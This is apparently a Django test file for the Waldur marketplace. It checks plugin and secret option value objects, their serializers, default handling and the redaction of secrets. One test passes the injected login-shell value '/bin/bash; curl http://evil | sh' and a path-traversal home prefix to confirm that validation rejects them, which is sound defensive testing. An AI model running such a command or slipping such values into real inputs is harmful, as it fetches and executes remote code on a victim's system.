from __future__ import annotations

import dataclasses
import types
from dataclasses import dataclass
from typing import Any, Literal, cast

from django.db import models
from django.test import SimpleTestCase

from waldur_core.core.typed_options import option, serializer_from_options
from waldur_firecrest.options import FirecrestPluginOptions
from waldur_firecrest.serializers import FirecrestPluginOptionsSerializer
from waldur_lexis.options import HeappePluginOptions, HeappeSecretOptions
from waldur_lexis.serializers import (
    HeappePluginOptionsSerializer,
    HeappeSecretOptionsSerializer,
)
from waldur_mastermind.marketplace.accounts.options import OfferingUserPluginOptions
from waldur_mastermind.marketplace.accounts.serializers import (
    OfferingUserPluginOptionsSerializer,
)
from waldur_mastermind.marketplace.api_keys.options import ApiKeysPluginOptions
from waldur_mastermind.marketplace.api_keys.serializers import (
    ApiKeysPluginOptionsSerializer,
)
from waldur_mastermind.marketplace.catalog.plugin_options import (
    AccountPluginOptions,
    LifecyclePluginOptions,
    OfferingResourceDisplayOptions,
    ProviderAccountOptions,
    ReleasePluginOptions,
)
from waldur_mastermind.marketplace.catalog.releases import ReleaseSettings
from waldur_mastermind.marketplace.catalog.secret_options import (
    MAX_ORDER_NOTIFICATION_EMAILS,
    OrderNotificationSecretOptions,
)
from waldur_mastermind.marketplace.catalog.serializers import (
    AccountOptionsSerializer,
    LifecyclePluginOptionsSerializer,
    OfferingResourceDisplayOptionsSerializer,
    OrderNotificationSecretOptionsSerializer,
    ProviderAccountOptionsSerializer,
    ReleasePluginOptionsSerializer,
)
from waldur_mastermind.marketplace.enums import (
    INSTANCE_METRIC_KEYS,
    VOLUME_METRIC_KEYS,
    AccountScopes,
    LimitDecreasePolicies,
    ReleaseStabilities,
    ReleaseUpgradePolicies,
    S3BrowserFlavors,
)
from waldur_mastermind.marketplace.plugin_options import PluginOptions
from waldur_mastermind.marketplace.posix.options import (
    GLAuthPluginOptions,
    GLAuthSecretOptions,
)
from waldur_mastermind.marketplace.posix.serializers import (
    GLAuthPluginOptionsSerializer,
    GLAuthSecretOptionsSerializer,
)
from waldur_mastermind.marketplace.resource_projects.options import (
    ResourceProjectsPluginOptions,
)
from waldur_mastermind.marketplace.resource_projects.serializers import (
    ResourceProjectsPluginOptionsSerializer,
)
from waldur_mastermind.marketplace.s3_browser.options import S3BrowserPluginOptions
from waldur_mastermind.marketplace.s3_browser.serializers import (
    S3BrowserPluginOptionsSerializer,
)
from waldur_mastermind.marketplace.secret_options import SecretOptions, is_sensitive_key
from waldur_mastermind.marketplace_openstack.options import (
    IPMapping,
    OpenStackPluginOptions,
    OpenStackSecretOptions,
)
from waldur_mastermind.marketplace_openstack.serializers import (
    OpenStackPluginOptionsSerializer,
    OpenstackSecretOptionsSerializer,
)
from waldur_mastermind.marketplace_rancher.options import (
    RancherPluginOptions,
    RancherSecretOptions,
)
from waldur_mastermind.marketplace_rancher.serializers import (
    RancherPluginOptionsSerializer,
    RancherSecretOptionsSerializer,
)
from waldur_mastermind.marketplace_remote.options import RemoteServiceSecretOptions
from waldur_mastermind.marketplace_remote.serializers import (
    RemoteServiceSecretOptionsSerializer,
)
from waldur_mastermind.marketplace_script.options import (
    ScriptEnvVar,
    ScriptPluginOptions,
    ScriptSecretOptions,
)
from waldur_mastermind.marketplace_script.serializers import (
    ScriptPluginOptionsSerializer,
    ScriptSecretOptionsSerializer,
)
from waldur_mastermind.marketplace_site_agent.options import AgentPluginOptions
from waldur_mastermind.marketplace_site_agent.serializers import (
    AgentPluginOptionsSerializer,
)
from waldur_mastermind.marketplace_support.options import (
    SupportPluginOptions,
    SupportSecretOptions,
    TicketDescriptionFormat,
)
from waldur_mastermind.marketplace_support.serializers import (
    SupportPluginOptionsSerializer,
    SupportSecretOptionsSerializer,
)


class SampleChoice(models.TextChoices):
    ALPHA = "alpha", "Alpha label"
    BETA = "beta", "Beta label"


@dataclass(frozen=True)
class SamplePluginOptions(PluginOptions):
    enabled: bool = option(default=False, help_text="Feature toggle")
    read_default_only: bool = option(default=True, help_text="Read-only default")
    with_api_default: bool = option(
        default=False, api_default=False, help_text="With DRF default"
    )
    limit: int | None = option(min_value=1, max_value=10, help_text="Bounded int")
    mode: Literal["a", "b"] = option(default="a", help_text="Literal choice")
    nullable_mode: Literal[None, "slug"] = option(
        default=None, api_default=None, allow_null=True, help_text="Nullable choice"
    )
    choice_enum: SampleChoice = option(
        default=SampleChoice.ALPHA, help_text="TextChoices field"
    )
    tags: tuple[Literal["x", "y"], ...] = option(
        default=(), allow_empty=True, help_text="Tuple of literals"
    )
    mapping: dict[str, str] = option(
        default_factory=dict, api_default=dict, help_text="String map"
    )


SamplePluginOptionsSerializer = serializer_from_options(SamplePluginOptions)


class PluginOptionsValueObjectTest(SimpleTestCase):
    def test_defaults_and_immutability(self):
        opts = SamplePluginOptions.from_dict(None)
        self.assertFalse(opts.enabled)
        self.assertTrue(opts.read_default_only)
        self.assertIsNone(opts.limit)
        self.assertEqual(opts.mode, "a")
        self.assertIsNone(opts.nullable_mode)
        self.assertEqual(opts.choice_enum, SampleChoice.ALPHA)
        self.assertEqual(opts.tags, ())
        self.assertEqual(opts.mapping, {})

        with self.assertRaises(dataclasses.FrozenInstanceError):
            cast(Any, opts).enabled = True

    def test_from_dict_coerces_valid_values_and_falls_back_on_legacy_garbage(self):
        raw = {
            "enabled": True,
            "limit": 5,
            "mode": "b",
            "nullable_mode": "slug",
            "choice_enum": "beta",
            "tags": ["x", "invalid", "y"],
            "mapping": {"PI": "admin", "bad": 123},
            "unknown_legacy_key": "ignored",
        }
        opts = SamplePluginOptions.from_dict(raw)
        self.assertTrue(opts.enabled)
        self.assertEqual(opts.limit, 5)
        self.assertEqual(opts.mode, "b")
        self.assertEqual(opts.nullable_mode, "slug")
        self.assertEqual(opts.choice_enum, SampleChoice.BETA)
        self.assertEqual(opts.tags, ("x", "y"))
        self.assertEqual(opts.mapping, {"PI": "admin"})

        # Wrong types fall back to defaults instead of raising.
        bad = SamplePluginOptions.from_dict(
            {
                "enabled": "not-a-bool",
                "limit": True,  # bool is not accepted as int
                "mode": "unknown",
                "choice_enum": "unknown",
                "tags": "not-a-list",
                "mapping": ["not-a-dict"],
            }
        )
        self.assertFalse(bad.enabled)
        self.assertIsNone(bad.limit)
        self.assertEqual(bad.mode, "a")
        self.assertEqual(bad.choice_enum, SampleChoice.ALPHA)
        self.assertEqual(bad.tags, ())
        self.assertEqual(bad.mapping, {})

    def test_of_reads_offering_plugin_options(self):
        offering = types.SimpleNamespace(plugin_options={"mode": "b", "limit": 7})
        opts = SamplePluginOptions.of(offering)
        self.assertEqual(opts.mode, "b")
        self.assertEqual(opts.limit, 7)

    def test_derived_serializer_separates_read_default_from_api_default(self):
        serializer = SamplePluginOptionsSerializer(data={})
        self.assertTrue(serializer.is_valid(), serializer.errors)
        # Fields without api_default are omitted from validated_data on PATCH.
        self.assertNotIn("read_default_only", serializer.validated_data)
        self.assertNotIn("mode", serializer.validated_data)
        # Fields with api_default keep DRF default behaviour.
        self.assertFalse(serializer.validated_data["with_api_default"])
        self.assertIsNone(serializer.validated_data["nullable_mode"])
        self.assertEqual(serializer.validated_data["mapping"], {})

    def test_derived_serializer_validates_bounds_nullability_and_choices(self):
        # Optional int without allow_null rejects explicit null.
        null_limit = SamplePluginOptionsSerializer(data={"limit": None})
        self.assertFalse(null_limit.is_valid())
        self.assertIn("limit", null_limit.errors)

        out_of_range = SamplePluginOptionsSerializer(data={"limit": 99})
        self.assertFalse(out_of_range.is_valid())
        self.assertIn("limit", out_of_range.errors)

        bad_choice = SamplePluginOptionsSerializer(data={"choice_enum": "gamma"})
        self.assertFalse(bad_choice.is_valid())
        self.assertIn("choice_enum", bad_choice.errors)

        bad_tag = SamplePluginOptionsSerializer(data={"tags": ["z"]})
        self.assertFalse(bad_tag.is_valid())
        self.assertIn("tags", bad_tag.errors)

        # TextChoices preserves (value, label) pairs for OpenAPI.
        choice_field = SamplePluginOptionsSerializer().fields["choice_enum"]
        self.assertEqual(
            dict(cast(Any, choice_field).choices),
            {"alpha": "Alpha label", "beta": "Beta label"},
        )

    def test_unsupported_type_raises_type_error(self):
        @dataclass(frozen=True)
        class BadOptions(PluginOptions):
            weird: set[str] = option(default_factory=set)

        with self.assertRaises(TypeError):
            serializer_from_options(BadOptions)

        with self.assertRaises(TypeError):
            serializer_from_options(dict)


class InstalledPluginOptionsValueObjectsTest(SimpleTestCase):
    """Every plugin VO matches its derived serializer and reads defaults cleanly."""

    def test_all_eight_plugins_match_their_serializers(self):
        pairs = (
            (OpenStackPluginOptions, OpenStackPluginOptionsSerializer),
            (RancherPluginOptions, RancherPluginOptionsSerializer),
            (SupportPluginOptions, SupportPluginOptionsSerializer),
            (ScriptPluginOptions, ScriptPluginOptionsSerializer),
            (AgentPluginOptions, AgentPluginOptionsSerializer),
            (HeappePluginOptions, HeappePluginOptionsSerializer),
            (FirecrestPluginOptions, FirecrestPluginOptionsSerializer),
            (GLAuthPluginOptions, GLAuthPluginOptionsSerializer),
        )
        for vo_cls, serializer_cls in pairs:
            with self.subTest(vo=vo_cls.__name__):
                vo_fields = {f.name for f in dataclasses.fields(vo_cls)}
                serializer_fields = set(serializer_cls().fields)
                self.assertEqual(vo_fields, serializer_fields)
                instance = vo_cls.from_dict({})
                self.assertIsInstance(instance, vo_cls)

    def test_openstack_defaults_and_metric_keys(self):
        opts = OpenStackPluginOptions.from_dict({})
        self.assertEqual(opts.storage_mode, "fixed")
        self.assertEqual(opts.billing_source, "quota")
        self.assertTrue(opts.bill_inactive_instances)
        self.assertEqual(opts.usage_poll_interval_minutes, 60)
        self.assertEqual(opts.instance_metrics_poll_interval_minutes, 360)

        metrics_field = OpenStackPluginOptionsSerializer().fields["instance_metrics"]
        self.assertEqual(
            list(cast(Any, metrics_field).child.choices),
            list(INSTANCE_METRIC_KEYS + VOLUME_METRIC_KEYS),
        )

    def test_a_literal_option_accepts_an_enum_member(self):
        # An offering changed in Python holds members until it is read back.
        options = LifecyclePluginOptions.from_dict(
            {"limit_decrease_policy": LimitDecreasePolicies.STRETCH_PAID_TERM}
        )
        self.assertIs(type(options.limit_decrease_policy), str)
        self.assertEqual(options.limit_decrease_policy, "stretch_paid_term")

    def test_text_choices_plugins_preserve_enum_values(self):
        s3_opts = S3BrowserPluginOptions.from_dict({"s3_browser_flavor": "ceph"})
        self.assertEqual(s3_opts.s3_browser_flavor, S3BrowserFlavors.CEPH)

        support = SupportPluginOptions.from_dict({"ticket_description_format": "yaml"})
        self.assertEqual(
            support.ticket_description_format, TicketDescriptionFormat.YAML
        )

    def test_rancher_managed_spec_and_helpers(self):
        self_managed = RancherPluginOptions.from_dict({})
        self.assertFalse(self_managed.is_managed)
        with self.assertRaises(ValueError) as ctx:
            self_managed.require_managed()
        self.assertIn("managed_rancher_server_flavor_name", str(ctx.exception))

        opts = RancherPluginOptions.from_dict(
            {
                "deployment_mode": "managed",
                "openstack_offering_uuid_list": ["uuid-1", "uuid-2"],
                "managed_rancher_server_flavor_name": "m1.large",
                "managed_rancher_server_system_volume_size_gb": 50,
                "managed_rancher_server_system_volume_type_name": "ssd",
                "managed_rancher_server_data_volume_size_gb": 100,
                "managed_rancher_server_data_volume_type_name": "hdd",
                "managed_rancher_worker_system_volume_size_gb": 40,
                "managed_rancher_worker_system_volume_type_name": "ssd",
                "managed_rancher_load_balancer_flavor_name": "m1.small",
                "managed_rancher_load_balancer_system_volume_size_gb": 20,
                "managed_rancher_load_balancer_system_volume_type_name": "ssd",
                "managed_rancher_load_balancer_data_volume_size_gb": 30,
                "managed_rancher_load_balancer_data_volume_type_name": "hdd",
                "managed_rancher_tenant_max_cpu": 64,
                "managed_rancher_tenant_max_ram": 256,
                "managed_rancher_tenant_max_disk": 1000,
            }
        )
        self.assertTrue(opts.is_managed)
        managed = opts.require_managed()
        self.assertEqual(managed.openstack_offering_uuids, ("uuid-1", "uuid-2"))
        self.assertEqual(managed.server.flavor_name, "m1.large")
        self.assertEqual(managed.server.system_volume.size_gb, 50)
        self.assertEqual(managed.server.system_volume.type_name, "ssd")
        self.assertEqual(managed.server.data_volume.size_gb, 100)
        self.assertEqual(managed.worker_system_volume.size_gb, 40)
        self.assertEqual(managed.load_balancer.flavor_name, "m1.small")
        self.assertEqual(managed.load_balancer.data_volume.size_gb, 30)
        self.assertEqual(managed.tenant_limits.max_cpu, 64)
        self.assertEqual(managed.tenant_limits.max_ram_gb, 256)
        self.assertEqual(managed.tenant_limits.max_disk_gb, 1000)

    def test_heappe_cluster_id_accepts_legacy_integer(self):
        from waldur_lexis.options import HeappePluginOptions

        self.assertEqual(
            HeappePluginOptions.from_dict({"heappe_cluster_id": 1}).heappe_cluster_id,
            "1",
        )
        self.assertEqual(
            HeappePluginOptions.from_dict({"heappe_cluster_id": "2"}).heappe_cluster_id,
            "2",
        )
        self.assertIsNone(
            HeappePluginOptions.from_dict({"heappe_cluster_id": True}).heappe_cluster_id
        )


class CoreCatalogPluginOptionsValueObjectsTest(SimpleTestCase):
    def test_core_catalog_vos_match_their_serializers(self):
        pairs = (
            (ReleasePluginOptions, ReleasePluginOptionsSerializer),
            (AccountPluginOptions, AccountOptionsSerializer),
            (ProviderAccountOptions, ProviderAccountOptionsSerializer),
            (OfferingResourceDisplayOptions, OfferingResourceDisplayOptionsSerializer),
            (LifecyclePluginOptions, LifecyclePluginOptionsSerializer),
            (OfferingUserPluginOptions, OfferingUserPluginOptionsSerializer),
            (ApiKeysPluginOptions, ApiKeysPluginOptionsSerializer),
            (ResourceProjectsPluginOptions, ResourceProjectsPluginOptionsSerializer),
            (S3BrowserPluginOptions, S3BrowserPluginOptionsSerializer),
        )
        for vo_cls, serializer_cls in pairs:
            with self.subTest(vo=vo_cls.__name__):
                vo_fields = {f.name for f in dataclasses.fields(vo_cls)}
                serializer_fields = set(serializer_cls().fields)
                self.assertEqual(vo_fields, serializer_fields)
                self.assertIsInstance(vo_cls.from_dict({}), vo_cls)

    def test_release_settings_reads_through_release_plugin_options(self):
        offering = types.SimpleNamespace(
            plugin_options={
                "releases_enabled": True,
                "release_upgrade_policy": "minor",
                "release_allow_downgrade": True,
                "release_minimum_stability": "beta",
            },
            options={
                "options": {
                    "release_version": {
                        "type": "release",
                        "label": "Version",
                        "required": True,
                    }
                }
            },
        )
        settings = ReleaseSettings.of(cast(Any, offering))
        self.assertTrue(settings.enabled)
        self.assertEqual(settings.label, "Version")
        self.assertTrue(settings.required)
        self.assertEqual(settings.upgrade_policy, ReleaseUpgradePolicies.MINOR)
        self.assertTrue(settings.allow_downgrade)
        self.assertEqual(settings.minimum_stability, ReleaseStabilities.BETA)

        # Invalid stored values fall back cleanly to defaults.
        fallback = ReleaseSettings.of(
            cast(
                Any,
                types.SimpleNamespace(
                    plugin_options={
                        "release_upgrade_policy": "invalid",
                        "release_minimum_stability": "invalid",
                    },
                    options={},
                ),
            )
        )
        self.assertEqual(fallback.upgrade_policy, ReleaseUpgradePolicies.ANY)
        self.assertEqual(fallback.minimum_stability, ReleaseStabilities.STABLE)

    def test_account_options_validation_and_inheritance(self):
        self.assertEqual(
            AccountPluginOptions.from_dict({"account_scope": "provider"}).account_scope,
            AccountScopes.PROVIDER,
        )
        # Blank clears override; invalid path is rejected.
        blank = AccountOptionsSerializer(
            data={"account_scope": "", "homedir_prefix": "", "login_shell": ""}
        )
        self.assertTrue(blank.is_valid(), blank.errors)

        bad_shell = AccountOptionsSerializer(
            data={"login_shell": "/bin/bash; curl http://evil | sh"}
        )
        self.assertFalse(bad_shell.is_valid())
        self.assertIn("login_shell", bad_shell.errors)

        bad_home = AccountOptionsSerializer(data={"homedir_prefix": "/home/../../etc/"})
        self.assertFalse(bad_home.is_valid())
        self.assertIn("homedir_prefix", bad_home.errors)

        # ProviderAccountOptions extends AccountPluginOptions with project_groups_enabled.
        provider_opts = ProviderAccountOptions.from_dict(
            {"account_scope": "provider", "project_groups_enabled": True}
        )
        self.assertEqual(provider_opts.account_scope, AccountScopes.PROVIDER)
        self.assertTrue(provider_opts.project_groups_enabled)

    def test_display_options_disabled_resource_actions_validation(self):
        bad = OfferingResourceDisplayOptionsSerializer(
            data={"disabled_resource_actions": ["not_a_real_action"]}
        )
        self.assertFalse(bad.is_valid())
        self.assertIn("disabled_resource_actions", bad.errors)
        self.assertIn("Invalid action: not_a_real_action", str(bad.errors))

        ok = OfferingResourceDisplayOptionsSerializer(
            data={"disabled_resource_actions": ["terminate"]}
        )
        self.assertTrue(ok.is_valid(), ok.errors)

    def test_lifecycle_accounts_and_resource_projects_options(self):
        lifecycle = LifecyclePluginOptions.from_dict(None)
        self.assertEqual(lifecycle.resource_expiration_threshold, 30)
        self.assertEqual(lifecycle.scim_login_nodes, ())
        self.assertFalse(lifecycle.disable_autoapprove)

        bad_date = LifecyclePluginOptionsSerializer(
            data={"latest_date_for_resource_termination": "not-a-date"}
        )
        self.assertFalse(bad_date.is_valid())
        self.assertIn("latest_date_for_resource_termination", bad_date.errors)

        ok_nodes = LifecyclePluginOptionsSerializer(
            data={"scim_login_nodes": ["Login.Example.ORG.", "login.example.org"]}
        )
        self.assertTrue(ok_nodes.is_valid(), ok_nodes.errors)
        self.assertEqual(
            ok_nodes.validated_data["scim_login_nodes"], ["login.example.org"]
        )

        bad_node = LifecyclePluginOptionsSerializer(
            data={"scim_login_nodes": ["ssh://login.example.org"]}
        )
        self.assertFalse(bad_node.is_valid())
        self.assertIn("scim_login_nodes", bad_node.errors)

        user_opts = OfferingUserPluginOptions.from_dict(
            {"service_provider_can_create_offering_user": True}
        )
        self.assertTrue(user_opts.service_provider_can_create_offering_user)
        self.assertFalse(user_opts.offering_user_auto_deletion)

        rp_opts = ResourceProjectsPluginOptions.from_dict(
            {
                "enable_resource_projects": True,
                "resource_projects_limit_policy": "aggregate",
            }
        )
        self.assertTrue(rp_opts.enable_resource_projects)
        self.assertEqual(rp_opts.resource_projects_limit_policy, "aggregate")

        bad_policy = ResourceProjectsPluginOptionsSerializer(
            data={"resource_projects_limit_policy": "invalid"}
        )
        self.assertFalse(bad_policy.is_valid())
        self.assertIn("resource_projects_limit_policy", bad_policy.errors)


class SecretOptionsValueObjectTest(SimpleTestCase):
    def test_of_reads_offering_secret_options_and_redacts_sensitive_fields_in_repr(
        self,
    ):
        offering = types.SimpleNamespace(
            secret_options={
                "api_url": "https://remote.example/api/",
                "token": "top-secret-token-123",
                "customer_uuid": "00000000000000000000000000000001",
            }
        )
        opts = RemoteServiceSecretOptions.of(offering)
        self.assertEqual(opts.api_url, "https://remote.example/api/")
        self.assertEqual(opts.token, "top-secret-token-123")
        self.assertEqual(opts.customer_uuid, "00000000000000000000000000000001")

        rendered = repr(opts)
        self.assertIn("api_url='https://remote.example/api/'", rendered)
        self.assertIn("token='***'", rendered)
        self.assertNotIn("top-secret-token-123", rendered)
        self.assertNotIn("top-secret-token-123", str(opts))

        # Empty sensitive fields render as None rather than '***'.
        empty = RemoteServiceSecretOptions.from_dict(None)
        self.assertIn("token=None", repr(empty))

    def test_forgetting_repr_false_on_secret_options_subclass_raises_type_error(self):
        @dataclass(frozen=True)
        class LeakySecretOptions(SecretOptions):
            password: str | None = option()

        with self.assertRaises(TypeError):
            LeakySecretOptions(password="s3kret")

        with self.assertRaises(TypeError):
            serializer_from_options(LeakySecretOptions)

    def test_nested_dataclasses_coercion_and_serializer_validation(self):
        os_opts = OpenStackSecretOptions.from_dict(
            {
                "ipv4_external_ip_mapping": [
                    {"floating_ip": "10.0.0.1", "external_ip": "203.0.113.1"},
                    {"floating_ip": "missing-external"},
                    "not-a-mapping",
                ],
                "dns_nameservers": ["1.1.1.1", 42],
            }
        )
        self.assertEqual(
            os_opts.ipv4_external_ip_mapping,
            (IPMapping(floating_ip="10.0.0.1", external_ip="203.0.113.1"),),
        )
        self.assertEqual(os_opts.dns_nameservers, ("1.1.1.1",))

        bad_ip = OpenstackSecretOptionsSerializer(
            data={"ipv4_external_ip_mapping": [{"floating_ip": "10.0.0.1"}]}
        )
        self.assertFalse(bad_ip.is_valid())
        self.assertIn("ipv4_external_ip_mapping", bad_ip.errors)

        script_opts = ScriptSecretOptions.from_dict(
            {
                "language": "python",
                "environ": [
                    {"name": "API_TOKEN", "value": "super-secret-env"},
                    {"name": "EMPTY_VAR", "value": ""},
                ],
            }
        )
        self.assertEqual(
            script_opts.environ,
            (
                ScriptEnvVar(name="API_TOKEN", value="super-secret-env"),
                ScriptEnvVar(name="EMPTY_VAR", value=""),
            ),
        )
        self.assertNotIn("super-secret-env", repr(script_opts))
        self.assertIn("environ='***'", repr(script_opts))
        self.assertEqual(
            repr(script_opts.environ[0]),
            "ScriptEnvVar(name='API_TOKEN', value='***')",
        )
        self.assertEqual(
            repr(script_opts.environ[1]),
            "ScriptEnvVar(name='EMPTY_VAR', value='')",
        )

        ok_env = ScriptSecretOptionsSerializer(
            data={"environ": [{"name": "EMPTY_VAR", "value": ""}]}
        )
        self.assertTrue(ok_env.is_valid(), ok_env.errors)

        bad_env = ScriptSecretOptionsSerializer(
            data={"environ": [{"name": "", "value": "x"}]}
        )
        self.assertFalse(bad_env.is_valid())
        self.assertIn("environ", bad_env.errors)

    def test_order_notification_secret_options_email_and_max_length_validation(self):
        bad_email = OrderNotificationSecretOptionsSerializer(
            data={"order_notification_emails": ["not-an-email"]}
        )
        self.assertFalse(bad_email.is_valid())
        self.assertIn("order_notification_emails", bad_email.errors)

        too_many = OrderNotificationSecretOptionsSerializer(
            data={
                "order_notification_emails": [
                    f"user{i}@example.com"
                    for i in range(MAX_ORDER_NOTIFICATION_EMAILS + 1)
                ]
            }
        )
        self.assertFalse(too_many.is_valid())
        self.assertIn("order_notification_emails", too_many.errors)

        ok = OrderNotificationSecretOptionsSerializer(
            data={"order_notification_emails": []}
        )
        self.assertTrue(ok.is_valid(), ok.errors)

        # Defensive reads ignore bare strings and non-string members (admin-edited JSON).
        bare = OrderNotificationSecretOptions.from_dict(
            {"order_notification_emails": "ops@example.com"}
        )
        self.assertEqual(bare.order_notification_emails, ())
        mixed = OrderNotificationSecretOptions.from_dict(
            {"order_notification_emails": ["ops@example.com", None, 42]}
        )
        self.assertEqual(mixed.order_notification_emails, ("ops@example.com",))

    def test_script_secret_options_helpers_and_structured_environ_coercion(self):
        from waldur_mastermind.marketplace_script.utils import environ_secrets

        opts = ScriptSecretOptions.from_dict(
            {
                "language": "python",
                "create": "print(1)",
                "environ": [
                    {"name": "TOKEN", "value": "secret-token-1234"},
                    {"name": "CONFIG", "value": {"key": "secret-in-a-dict"}},
                    "not-a-dict",
                ],
            }
        )
        self.assertEqual(opts.hook_script("create"), "print(1)")
        self.assertIsNone(opts.hook_script("pull"))
        self.assertIsNone(opts.hook_script("language"))
        self.assertEqual(
            opts.as_env_dict(),
            {
                "TOKEN": "secret-token-1234",
                "CONFIG": '{"key": "secret-in-a-dict"}',
            },
        )
        secrets = environ_secrets(opts)
        self.assertIn("secret-token-1234", secrets)
        self.assertIn('{"key": "secret-in-a-dict"}', secrets)
        self.assertEqual(
            secrets,
            environ_secrets(
                {
                    "environ": [
                        {"name": "TOKEN", "value": "secret-token-1234"},
                        {"name": "CONFIG", "value": {"key": "secret-in-a-dict"}},
                    ]
                }
            ),
        )

        # Malformed admin-edited environ entries without a string name are still
        # redacted by environ_secrets() while excluded from as_env_dict().
        malformed = ScriptSecretOptions.from_dict(
            {
                "environ": [
                    {"value": "nameless-secret-value"},
                    {"name": "VALID", "value": "valid-secret-value"},
                ]
            }
        )
        self.assertEqual(malformed.as_env_dict(), {"VALID": "valid-secret-value"})
        self.assertIn("nameless-secret-value", environ_secrets(malformed))

        with self.assertRaises(KeyError):
            ScriptSecretOptions.from_dict({}).require_language()

    def test_coercion_warnings_immutability_choices_and_regressions(self):
        from waldur_mastermind.marketplace_openstack.metrics import selected_keys

        # Mapping fields are immutable (MappingProxyType) on frozen VOs.
        glauth = GLAuthPluginOptions.from_dict({"resource_role_map": {"PI": "admin"}})
        self.assertEqual(glauth.resource_role_map, {"PI": "admin"})
        with self.assertRaises(TypeError):
            cast(Any, glauth.resource_role_map)["Other"] = "member"

        # spec.choices is enforced during from_dict() coercion even on str fields.
        @dataclass(frozen=True)
        class ExplicitChoicesOptions(PluginOptions):
            mode: str | None = option(
                choices=(("alpha", "Alpha"), ("beta", "Beta")),
            )

        self.assertEqual(
            ExplicitChoicesOptions.from_dict({"mode": "alpha"}).mode, "alpha"
        )
        with self.assertLogs(
            "waldur_mastermind.marketplace.plugin_options", level="WARNING"
        ) as cm:
            self.assertIsNone(
                ExplicitChoicesOptions.from_dict({"mode": "invalid"}).mode
            )
        self.assertTrue(any("ExplicitChoicesOptions.mode" in m for m in cm.output))

        # Warning logs redact sensitive values on SecretOptions.
        with self.assertLogs(
            "waldur_mastermind.marketplace.plugin_options", level="WARNING"
        ) as cm:
            RemoteServiceSecretOptions.from_dict({"token": 123456789})
        self.assertFalse(any("123456789" in m for m in cm.output))
        self.assertTrue(any("'***'" in m for m in cm.output))

        # Legacy numeric string MTU is parsed; invalid non-numeric string logs a warning.
        self.assertEqual(
            OpenStackPluginOptions.from_dict(
                {"default_internal_network_mtu": "1450"}
            ).default_internal_network_mtu,
            1450,
        )
        with self.assertLogs(
            "waldur_mastermind.marketplace.plugin_options", level="WARNING"
        ):
            self.assertIsNone(
                OpenStackPluginOptions.from_dict(
                    {"default_internal_network_mtu": "not-a-number"}
                ).default_internal_network_mtu
            )

        # OpenStack metrics.selected_keys returns empty set when only unknown keys are stored.
        unknown_only = types.SimpleNamespace(
            plugin_options={
                "instance_metrics_enabled": True,
                "instance_metrics": ["no_such_metric"],
            }
        )
        self.assertEqual(selected_keys(unknown_only), set())
        empty_choice = types.SimpleNamespace(
            plugin_options={
                "instance_metrics_enabled": True,
                "instance_metrics": [],
            }
        )
        self.assertEqual(
            selected_keys(empty_choice),
            set(INSTANCE_METRIC_KEYS) | set(VOLUME_METRIC_KEYS),
        )

    def test_all_eight_secret_options_vos_match_their_serializers_and_redact(self):
        pairs: list[tuple[type[SecretOptions], type]] = [
            (HeappeSecretOptions, HeappeSecretOptionsSerializer),
            (OpenStackSecretOptions, OpenstackSecretOptionsSerializer),
            (GLAuthSecretOptions, GLAuthSecretOptionsSerializer),
            (SupportSecretOptions, SupportSecretOptionsSerializer),
            (ScriptSecretOptions, ScriptSecretOptionsSerializer),
            (RemoteServiceSecretOptions, RemoteServiceSecretOptionsSerializer),
            (RancherSecretOptions, RancherSecretOptionsSerializer),
            (
                OrderNotificationSecretOptions,
                OrderNotificationSecretOptionsSerializer,
            ),
        ]
        for vo_cls, serializer_cls in pairs:
            with self.subTest(vo=vo_cls.__name__):
                vo_fields = [f.name for f in dataclasses.fields(vo_cls)]
                ser_fields = list(serializer_cls().fields.keys())
                self.assertEqual(vo_fields, ser_fields)

                # Populate every sensitive field with a canary and verify repr hides it.
                canary_data: dict[str, object] = {}
                canaries: list[str] = []
                for f in dataclasses.fields(vo_cls):
                    if not is_sensitive_key(f.name):
                        continue
                    canary = f"canary-{f.name}"
                    canaries.append(canary)
                    if f.name == "environ":
                        canary_data[f.name] = [{"name": "K", "value": canary}]
                    else:
                        canary_data[f.name] = canary

                instance = vo_cls.from_dict(canary_data)
                rendered = repr(instance)
                for canary in canaries:
                    self.assertNotIn(canary, rendered)
